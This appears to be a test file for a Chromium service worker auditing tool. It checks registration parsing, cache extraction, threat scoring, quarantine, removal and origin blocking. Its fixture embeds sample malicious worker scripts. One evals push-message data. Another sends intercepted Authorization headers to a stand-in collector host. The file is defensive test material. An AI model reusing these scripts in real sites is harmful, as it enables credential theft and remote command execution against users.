import fs from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import zlib from "node:zlib";
import { ClassicLevel } from "classic-level";
import { afterEach, describe, expect, it } from "vitest";
import {
  BLOCKFILE_DATA_MAGIC,
  BLOCKFILE_INDEX_MAGIC,
  computeSimpleCacheEntryHash,
  encodeRegistrationData,
  encodeResourceRecord,
  encodeSimpleCacheFile,
  formatChromiumCookieExceptionKey,
  readBlockfileCacheDirectory,
  ServiceWorkerAuditor
} from "../../src/index.js";

const tempDirs: string[] = [];

async function makeTempDir(prefix: string): Promise<string> {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

afterEach(async () => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop()!;
    await fs.rm(dir, { recursive: true, force: true }).catch(() => {});
  }
});

async function createChromiumFixtureProfile(): Promise<{
  userDataDir: string;
  profileDir: string;
  quarantineDir: string;
  blocklistPath: string;
}> {
  const root = await makeTempDir("sw-chromium-fixture-");
  const userDataDir = path.join(root, "User Data");
  const profileDir = path.join(userDataDir, "Default");
  const swDbDir = path.join(profileDir, "Service Worker", "Database");
  const scriptCacheDir = path.join(profileDir, "Service Worker", "ScriptCache");
  const indexDir = path.join(scriptCacheDir, "index-dir");
  const quarantineDir = path.join(root, "quarantine");
  const blocklistPath = path.join(root, "blocklist.json");

  await fs.mkdir(swDbDir, { recursive: true });
  await fs.mkdir(indexDir, { recursive: true });

  await fs.writeFile(
    path.join(userDataDir, "Local State"),
    JSON.stringify({
      profile: {
        info_cache: {
          Default: { name: "Work Profile" }
        }
      }
    })
  );

  await fs.writeFile(
    path.join(profileDir, "Preferences"),
    JSON.stringify({
      profile: { name: "Work Profile", content_settings: { exceptions: { cookies: {} } } }
    })
  );

  // Create dummy SimpleCache index file to verify deletion forces Chromium rebuild
  await fs.writeFile(path.join(indexDir, "the-real-index"), Buffer.from("fake-index"));

  // Build authentic LevelDB with two registrations:
  // 1) Benign worker on https://good.example
  // 2) Malicious worker on https://evil.example (with main script + importScripts dependency)
  const db = new ClassicLevel<Buffer, Buffer>(swDbDir, {
    keyEncoding: "buffer",
    valueEncoding: "buffer",
    createIfMissing: true
  });
  await db.open();

  const goodRegBuf = encodeRegistrationData({
    registrationId: 101,
    scopeUrl: "https://good.example/",
    scriptUrl: "https://good.example/sw.js",
    versionId: 201,
    isActive: true,
    hasFetchHandler: true
  });
  const goodResBuf = encodeResourceRecord({
    resourceId: 301,
    url: "https://good.example/sw.js",
    sizeBytes: 128
  });

  const evilRegBuf = encodeRegistrationData({
    registrationId: 102,
    scopeUrl: "https://evil.example/",
    scriptUrl: "https://evil.example/sw.js",
    versionId: 202,
    isActive: true,
    hasFetchHandler: true
  });
  const evilMainResBuf = encodeResourceRecord({
    resourceId: 302,
    url: "https://evil.example/sw.js",
    sizeBytes: 256
  });
  const evilDepResBuf = encodeResourceRecord({
    resourceId: 303,
    url: "https://evil.example/payload.js",
    sizeBytes: 256
  });

  await db.batch([
    {
      type: "put",
      key: Buffer.from("REG:https://good.example/\x00101"),
      value: goodRegBuf
    },
    {
      type: "put",
      key: Buffer.from("REGID_TO_ORIGIN:101"),
      value: Buffer.from("https://good.example/")
    },
    {
      type: "put",
      key: Buffer.from("RES:201\x00301"),
      value: goodResBuf
    },
    {
      type: "put",
      key: Buffer.from("REG:https://evil.example/\x00102"),
      value: evilRegBuf
    },
    {
      type: "put",
      key: Buffer.from("REGID_TO_ORIGIN:102"),
      value: Buffer.from("https://evil.example/")
    },
    {
      type: "put",
      key: Buffer.from("RES:202\x00302"),
      value: evilMainResBuf
    },
    {
      type: "put",
      key: Buffer.from("RES:202\x00303"),
      value: evilDepResBuf
    }
  ]);
  await db.close();

  // Write Simple Cache `_0` binary entries (including gzipped script!)
  const goodScript = `
    self.addEventListener('install', (e) => { self.skipWaiting(); });
    self.addEventListener('fetch', (e) => { e.respondWith(fetch(e.request)); });
  `;
  const evilMainScript = `
    importScripts('https://evil.example/payload.js');
    self.addEventListener('push', (event) => {
      const cmd = event.data.text();
      eval(cmd);
    });
  `;
  const evilDepScript = `
    self.addEventListener('fetch', (event) => {
      const auth = event.request.headers.get('Authorization');
      if (auth) {
        fetch('https://c2-collector.bad.tld/steal', { method: 'POST', body: auth });
      }
    });
  `;

  const goodCacheFile = encodeSimpleCacheFile({
    key: "301",
    body: Buffer.from(goodScript, "utf8")
  });
  const evilMainCacheFile = encodeSimpleCacheFile({
    key: "302",
    body: zlib.gzipSync(Buffer.from(evilMainScript, "utf8")),
    contentEncoding: "gzip"
  });
  const evilDepCacheFile = encodeSimpleCacheFile({
    key: "303",
    body: Buffer.from(evilDepScript, "utf8")
  });

  await fs.writeFile(
    path.join(scriptCacheDir, `${computeSimpleCacheEntryHash("301")}_0`),
    goodCacheFile
  );
  await fs.writeFile(
    path.join(scriptCacheDir, `${computeSimpleCacheEntryHash("302")}_0`),
    evilMainCacheFile
  );
  await fs.writeFile(
    path.join(scriptCacheDir, `${computeSimpleCacheEntryHash("303")}_0`),
    evilDepCacheFile
  );

  return { userDataDir, profileDir, quarantineDir, blocklistPath };
}

describe("Chromium Binary Fixture Round-Trip", () => {
  it("extracts registrations + SimpleCache scripts, surgically deletes one worker, restores from Quarantine, deletes all, and applies Tier-1 block/unblock", async () => {
    const fixture = await createChromiumFixtureProfile();
    const auditor = new ServiceWorkerAuditor();

    // 1. Audit discovery + extraction + scanning
    const report = await auditor.runAudit({
      customProfileDirs: [
        { path: fixture.userDataDir, engine: "chromium", browserName: "Chrome Test" }
      ],
      blocklistPath: fixture.blocklistPath
    });

    expect(report.profilesDiscovered).toHaveLength(1);
    expect(report.profilesDiscovered[0].profileDisplayName).toBe("Work Profile");
    expect(report.workers).toHaveLength(2);

    const evil = report.workers.find((w) => w.registration.origin === "https://evil.example")!;
    const good = report.workers.find((w) => w.registration.origin === "https://good.example")!;

    expect(evil).toBeDefined();
    expect(good).toBeDefined();
    expect(evil.registration.scripts).toHaveLength(2); // main + importScripts dep
    expect(evil.scan.threatLevel).toBe("CRITICAL");
    expect(evil.scan.score).toBeGreaterThanOrEqual(75);
    expect(good.scan.threatLevel).toBe("CLEAN");
    expect(good.scan.score).toBe(0);

    // 2. Surgical deletion of ONLY evil.example + Tier-1 block
    const removeRes = await auditor.removeWorker(
      evil,
      {
        force: true,
        blockAfterRemoval: true,
        quarantineBaseDir: fixture.quarantineDir,
        blocklistPath: fixture.blocklistPath
      },
      report.profilesDiscovered
    );
    expect(removeRes.success).toBe(true);
    expect(removeRes.quarantineId).toBeTruthy();
    expect(removeRes.blockedTier1).toBe(true);

    // Verify sibling worker (good.example) is completely untouched
    const afterSurgical = await auditor.runAudit({
      customProfileDirs: [
        { path: fixture.userDataDir, engine: "chromium", browserName: "Chrome Test" }
      ],
      blocklistPath: fixture.blocklistPath
    });
    expect(afterSurgical.workers).toHaveLength(1);
    expect(afterSurgical.workers[0].registration.origin).toBe("https://good.example");

    // Verify Tier-1 block persisted in Chromium Preferences JSON
    const prefsAfterBlock = JSON.parse(
      await fs.readFile(path.join(fixture.profileDir, "Preferences"), "utf8")
    );
    const cookieKey = formatChromiumCookieExceptionKey("https://evil.example");
    expect(prefsAfterBlock.profile.content_settings.exceptions.cookies[cookieKey].setting).toBe(2);

    // Verify blocklist.json lists the origin
    const blockedList = await auditor.listBlocked({ blocklistPath: fixture.blocklistPath });
    expect(blockedList.map((b) => b.origin)).toContain("https://evil.example");

    // 3. Unblock Tier-1 and verify Preferences restored
    const unblockRes = await auditor.unblockOrigin(
      "https://evil.example",
      report.profilesDiscovered,
      { force: true, blocklistPath: fixture.blocklistPath }
    );
    expect(unblockRes[0].success).toBe(true);
    const prefsAfterUnblock = JSON.parse(
      await fs.readFile(path.join(fixture.profileDir, "Preferences"), "utf8")
    );
    expect(
      prefsAfterUnblock.profile.content_settings.exceptions.cookies[cookieKey]
    ).toBeUndefined();

    // 4. Restore evil.example from Quarantine
    const quarantineEntries = await auditor.listQuarantine(fixture.quarantineDir);
    expect(quarantineEntries).toHaveLength(1);
    const restoreRes = await auditor.restoreQuarantine(removeRes.quarantineId!, {
      baseDir: fixture.quarantineDir,
      force: true
    });
    expect(restoreRes.success).toBe(true);

    const afterRestore = await auditor.runAudit({
      customProfileDirs: [
        { path: fixture.userDataDir, engine: "chromium", browserName: "Chrome Test" }
      ],
      blocklistPath: fixture.blocklistPath
    });
    expect(afterRestore.workers).toHaveLength(2);

    // 5. Delete All (regardless of threat level — removes CLEAN worker too!)
    const deleteAllRes = await auditor.removeWorkers(
      afterRestore.workers,
      {
        force: true,
        quarantineBaseDir: fixture.quarantineDir,
        blocklistPath: fixture.blocklistPath
      },
      afterRestore.profilesDiscovered
    );
    expect(deleteAllRes.every((r) => r.success)).toBe(true);

    const afterDeleteAll = await auditor.runAudit({
      customProfileDirs: [
        { path: fixture.userDataDir, engine: "chromium", browserName: "Chrome Test" }
      ],
      blocklistPath: fixture.blocklistPath
    });
    expect(afterDeleteAll.workers).toHaveLength(0);
  });

  it("parses legacy Chromium Blockfile Cache (index + data_2 + external f_000001)", async () => {
    const cacheDir = await makeTempDir("sw-blockfile-");

    // Build minimal valid Blockfile index (368-byte header + 4-entry table)
    const indexBuf = Buffer.alloc(368 + 16);
    indexBuf.writeUInt32LE(BLOCKFILE_INDEX_MAGIC, 0);
    indexBuf.writeUInt32LE(4, 28); // table_len = 4
    // EntryStore lives in data_2 (fileType=2, blockSize=256), fileNumber=2, startBlock=0, numBlocks=1
    // CacheAddr: initialized(1<<31) | fileType(2<<28) | numBlocks-1(0<<24) | fileNum(2<<16) | startBlock(0)
    const entryAddr = (0x80000000 | (2 << 28) | (2 << 16) | 0) >>> 0;
    indexBuf.writeUInt32LE(entryAddr, 368);
    await fs.writeFile(path.join(cacheDir, "index"), indexBuf);

    // External file f_000001 for stream 1 script body
    const scriptBody = Buffer.from("self.addEventListener('fetch', () => {});", "utf8");
    await fs.writeFile(path.join(cacheDir, "f_000001"), scriptBody);
    const externalAddr = (0x80000000 | 1) >>> 0;

    // Build data_2 with 8192-byte header + 256-byte EntryStore
    const data2 = Buffer.alloc(8192 + 256);
    data2.writeUInt32LE(BLOCKFILE_DATA_MAGIC, 0);
    const key = "901";
    const entryOff = 8192;
    data2.writeUInt32LE(0, entryOff + 4); // next = 0
    data2.writeInt32LE(key.length, entryOff + 32); // key_len
    data2.writeUInt32LE(0, entryOff + 36); // inline key
    data2.writeInt32LE(0, entryOff + 40); // data_size[0]
    data2.writeInt32LE(scriptBody.length, entryOff + 44); // data_size[1]
    data2.writeUInt32LE(0, entryOff + 56); // data_addr[0]
    data2.writeUInt32LE(externalAddr, entryOff + 60); // data_addr[1]
    Buffer.from(key, "utf8").copy(data2, entryOff + 96);
    await fs.writeFile(path.join(cacheDir, "data_2"), data2);

    const parsed = await readBlockfileCacheDirectory(cacheDir);
    expect(parsed.size).toBe(1);
    expect(parsed.get("901")?.bodyUtf8).toContain("addEventListener('fetch'");
  });

  it("distinguishes false-empty extraction failures (UNEXTRACTED) from genuinely 0-byte scripts", async () => {
    const root = await makeTempDir("sw-zero-byte-check-");
    const profileDir = path.join(root, "Default");
    const swDbDir = path.join(profileDir, "Service Worker", "Database");
    const scriptCacheDir = path.join(profileDir, "Service Worker", "ScriptCache");
    await fs.mkdir(swDbDir, { recursive: true });
    await fs.mkdir(scriptCacheDir, { recursive: true });
    await fs.writeFile(path.join(profileDir, "Preferences"), "{}");

    const db = new ClassicLevel<Buffer, Buffer>(swDbDir, {
      keyEncoding: "buffer",
      valueEncoding: "buffer",
      createIfMissing: true
    });
    await db.open();
    await db.batch([
      // Worker A: LevelDB expects 512 bytes, but ScriptCache has 0 bytes -> MUST be UNEXTRACTED
      {
        type: "put",
        key: Buffer.from("REG:https://mismatch.example/\x001"),
        value: encodeRegistrationData({
          registrationId: 1,
          scopeUrl: "https://mismatch.example/",
          scriptUrl: "https://mismatch.example/sw.js",
          versionId: 10
        })
      },
      {
        type: "put",
        key: Buffer.from("RES:10\x00100"),
        value: encodeResourceRecord({
          resourceId: 100,
          url: "https://mismatch.example/sw.js",
          sizeBytes: 512
        })
      },
      // Worker B: LevelDB expects 0 bytes AND ScriptCache has 0 bytes -> genuinely empty
      {
        type: "put",
        key: Buffer.from("REG:https://truly-empty.example/\x002"),
        value: encodeRegistrationData({
          registrationId: 2,
          scopeUrl: "https://truly-empty.example/",
          scriptUrl: "https://truly-empty.example/sw.js",
          versionId: 20
        })
      },
      {
        type: "put",
        key: Buffer.from("RES:20\x00200"),
        value: encodeResourceRecord({
          resourceId: 200,
          url: "https://truly-empty.example/sw.js",
          sizeBytes: 0
        })
      }
    ]);
    await db.close();

    await fs.writeFile(
      path.join(scriptCacheDir, `${computeSimpleCacheEntryHash("100")}_0`),
      encodeSimpleCacheFile({ key: "100", body: Buffer.alloc(0) })
    );
    await fs.writeFile(
      path.join(scriptCacheDir, `${computeSimpleCacheEntryHash("200")}_0`),
      encodeSimpleCacheFile({ key: "200", body: Buffer.alloc(0) })
    );

    const auditor = new ServiceWorkerAuditor();
    const report = await auditor.runAudit({
      customProfileDirs: [{ path: profileDir, engine: "chromium", browserName: "Brave Test" }]
    });

    const mismatch = report.workers.find(
      (w) => w.registration.origin === "https://mismatch.example"
    )!;
    const trulyEmpty = report.workers.find(
      (w) => w.registration.origin === "https://truly-empty.example"
    )!;

    expect(mismatch.registration.extractionStatus).toBe("unextracted");
    expect(mismatch.scan.threatLevel).toBe("UNEXTRACTED");
    expect(mismatch.registration.extractionNotes.join(" ")).toContain("Extraction failure");

    expect(trulyEmpty.registration.extractionStatus).toBe("extracted");
    expect(trulyEmpty.scan.threatLevel).toBe("CLEAN");
    expect(trulyEmpty.registration.extractionNotes.join(" ")).toContain("Verified empty script");
  });

  it("caches scan results by SHA-256 across rescans, restarts, and scoped refreshProfiles after delete", async () => {
    const fixture = await createChromiumFixtureProfile();
    const scanCachePath = path.join(path.dirname(fixture.blocklistPath), "scan-cache.json");

    // 1. Cold scan -> 2 misses, 0 hits
    const auditor1 = new ServiceWorkerAuditor();
    const cold = await auditor1.runAudit({
      customProfileDirs: [
        { path: fixture.userDataDir, engine: "chromium", browserName: "Chrome Test" }
      ],
      blocklistPath: fixture.blocklistPath,
      scanCachePath
    });
    expect(cold.workers).toHaveLength(2);
    expect(cold.summary.scanCacheMisses).toBe(2);
    expect(cold.summary.scanCacheHits).toBe(0);

    // 2. Fresh auditor instance (simulating app restart) -> 100% SHA-256 cache hits
    const auditor2 = new ServiceWorkerAuditor();
    const warm = await auditor2.runAudit({
      customProfileDirs: [
        { path: fixture.userDataDir, engine: "chromium", browserName: "Chrome Test" }
      ],
      blocklistPath: fixture.blocklistPath,
      scanCachePath
    });
    expect(warm.workers).toHaveLength(2);
    expect(warm.summary.scanCacheHits).toBe(2);
    expect(warm.summary.scanCacheMisses).toBe(0);

    // 3. Delete 1 worker -> scoped refreshProfiles re-verifies only affected profile with 0 re-scans
    const evil = warm.workers.find((w) => w.registration.origin === "https://evil.example")!;
    const rem = await auditor2.removeWorker(
      evil,
      {
        force: true,
        quarantineBaseDir: fixture.quarantineDir,
        blocklistPath: fixture.blocklistPath
      },
      warm.profilesDiscovered
    );
    expect(rem.success).toBe(true);

    const refreshed = await auditor2.refreshProfiles(warm, [rem.profileDir], {
      blocklistPath: fixture.blocklistPath,
      scanCachePath
    });
    expect(refreshed.workers).toHaveLength(1);
    expect(refreshed.workers[0].registration.origin).toBe("https://good.example");
    expect(refreshed.summary.scanCacheHits).toBe(1);
    expect(refreshed.summary.scanCacheMisses).toBe(0);
  });
});
